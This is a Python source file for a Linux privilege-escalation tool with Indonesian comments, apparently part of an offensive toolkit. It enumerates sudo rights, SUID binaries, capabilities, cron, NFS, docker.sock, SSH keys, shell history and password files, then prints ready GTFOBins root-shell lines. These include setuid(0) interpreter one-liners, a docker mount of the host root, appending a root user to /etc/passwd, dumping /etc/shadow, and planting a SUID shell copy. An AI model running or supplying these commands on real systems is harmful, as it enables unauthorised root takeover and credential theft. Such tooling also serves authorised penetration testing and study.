#!/usr/bin/env python3
"""privesc-linux - local enumeration with GTFOBins matching.

Runs 14 read-only checks, matches SUID/capabilities against GTFOBins entries,
and prints an exploit line per hit. `--print-only` emits the command set so it
can be pasted into a limited shell instead of executing here.
"""
import argparse
import json
import os
import re
import subprocess
import sys

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log

CHECKS = [
    ("ident", "id; uname -a; cat /etc/os-release 2>/dev/null | head -3; echo PATH=$PATH"),
    ("sudo", "sudo -n -l 2>&1 | head -40"),
    ("suid", "find / -perm -4000 -type f 2>/dev/null"),
    ("sgid", "find / -perm -2000 -type f 2>/dev/null | head -40"),
    ("caps", "getcap -r / 2>/dev/null"),
    ("cron", "ls -la /etc/cron* 2>/dev/null; cat /etc/crontab 2>/dev/null; "
             "ls -la /var/spool/cron/crontabs 2>/dev/null"),
    ("writable_etc", "ls -ld /etc /etc/passwd /etc/shadow /etc/sudoers 2>/dev/null"),
    ("nfs", "cat /etc/exports 2>/dev/null"),
    ("docker", "ls -l /var/run/docker.sock /run/docker.sock 2>/dev/null; id"),
    ("world_writable", "find / -xdev -type d -perm -0002 2>/dev/null | head -30"),
    ("ssh", "ls -la ~/.ssh 2>/dev/null; find / -name 'id_rsa' -o -name '*.pem' 2>/dev/null | head -10"),
    ("history", "cat ~/.bash_history 2>/dev/null | tail -40; ls -la ~/.mysql_history 2>/dev/null"),
    ("secrets", "grep -rIl 'password\\|passwd\\|secret' /var/www /opt /srv /home 2>/dev/null | head -20"),
    ("kernel", "uname -r; sudo --version 2>/dev/null | head -1; pkexec --version 2>/dev/null"),
]

GTFO = {
    "find": "find . -exec /bin/sh -p \\; -quit",
    "vim": "vim -c ':!/bin/sh'",
    "vi": "vi -c ':!/bin/sh'",
    "less": "less /etc/hosts   # lalu ketik !/bin/sh",
    "more": "more /etc/hosts   # lalu !/bin/sh",
    "man": "man man   # lalu !/bin/sh",
    "awk": "awk 'BEGIN{system(\"/bin/sh\")}'",
    "nmap": "nmap --interactive  # atau --script=<(echo 'os.execute(\"/bin/sh\")')",
    "tar": "tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh",
    "rsync": "rsync -e 'sh -c \"sh 0<&2 1>&2\"' 127.0.0.1:/dev/null",
    "zip": "zip /tmp/x /etc/hosts -T -TT 'sh #'",
    "python3": "python3 -c 'import os;os.setuid(0);os.system(\"/bin/sh\")'",
    "python": "python -c 'import os;os.setuid(0);os.system(\"/bin/sh\")'",
    "perl": "perl -e 'use POSIX;setuid(0);system(\"/bin/sh\")'",
    "ruby": "ruby -e 'Process.setuid(0); exec \"/bin/sh\"'",
    "node": "node -e 'process.setuid(0);require(\"child_process\").spawn(\"/bin/sh\",{stdio:\"inherit\"})'",
    "php": "php -r 'posix_setuid(0); system(\"/bin/sh\");'",
    "docker": "docker run -v /:/mnt --rm -it alpine chroot /mnt sh",
    "env": "env /bin/sh",
    "tee": "tee /etc/passwd   # tambah root2::0:0",
    "base64": "base64 /etc/shadow | base64 -d",
    "cp": "cp /bin/sh /tmp/sh; chmod 4755 /tmp/sh",
    "xargs": "xargs -a /dev/null sh",
}

HINTS = {
    "NOPASSWD": "sudo NOPASSWD terdeteksi - cocokkan binary dengan GTFOBins",
    "cap_setuid": "cap_setuid+ep pada interpreter -> setuid(0) langsung",
    "no_root_squash": "NFS no_root_squash -> mount lalu taruh binary SUID",
    "docker.sock": "docker.sock writable -> mount host root",
    "writable": "/etc/passwd atau /etc/shadow writable -> tambah user root",
}


def sh(cmd, timeout=45):
    try:
        return subprocess.run(["sh", "-c", cmd], capture_output=True, text=True,
                              timeout=timeout).stdout.strip()
    except Exception as e:
        return f"error: {e}"


def match_gtfo(path, out):
    base = os.path.basename(path)
    return GTFO.get(base)


def run(a):
    log.banner("privesc linux")
    if a.print_only:
        for name, cmd in CHECKS:
            log.info(name)
            log.raw(f"    {cmd}")
        return 0

    findings = []
    for name, cmd in CHECKS:
        out = sh(cmd, a.timeout)
        log.info(f"-- {name}")
        print("\n".join(out.splitlines()[: a.max_lines * 3]) if out else "    (kosong)")
        print()

        low = out.lower()
        if name == "sudo" and "nopasswd" in low:
            findings.append(("NOPASSWD", "sudo tanpa password"))
        if name == "suid":
            for line in out.splitlines():
                line = line.strip()
                if not line:
                    continue
                ex = match_gtfo(line, out)
                if ex:
                    findings.append(("GTFOBins", f"{line}  ->  {ex}"))
        if name == "caps" and ("cap_setuid" in low or "cap_setgid" in low):
            findings.append(("cap_setuid", out.splitlines()[0] if out else ""))
        if name == "nfs" and "no_root_squash" in low:
            findings.append(("no_root_squash", out[:200]))
        if name == "docker" and "docker.sock" in out:
            findings.append(("docker.sock", GTFO["docker"]))
        if name == "writable_etc":
            for line in out.splitlines():
                if line.endswith("passwd") or line.endswith("shadow"):
                    if line.startswith("-rw") and ("w" in line[:10][8]):
                        findings.append(("writable", line))

    print()
    if findings:
        log.ok(f"{len(findings)} jalur eskalasi")
        for kind, detail in findings:
            log.raw(f"  [{kind}] {detail[:200]}")
            if kind in HINTS:
                log.raw(f"     -> {HINTS[kind]}")
    else:
        log.warn("nol jalur klasik; lanjut kernel/manual")

    if a.out:
        log.save(os.path.dirname(a.out) or ".", os.path.basename(a.out),
                 json.dumps({"findings": findings}, indent=2))
        log.ok(f"-> {a.out}")
    if a.evidence:
        log.evidence(a.evidence, "privesc-linux.jsonl", {"findings": findings})
    return 0


def add_args(p):
    p.add_argument("--print-only", action="store_true")
    p.add_argument("--timeout", type=float, default=45)
    p.add_argument("--max-lines", type=int, default=4)
    p.add_argument("--out", default="")
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="privesc_linux", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
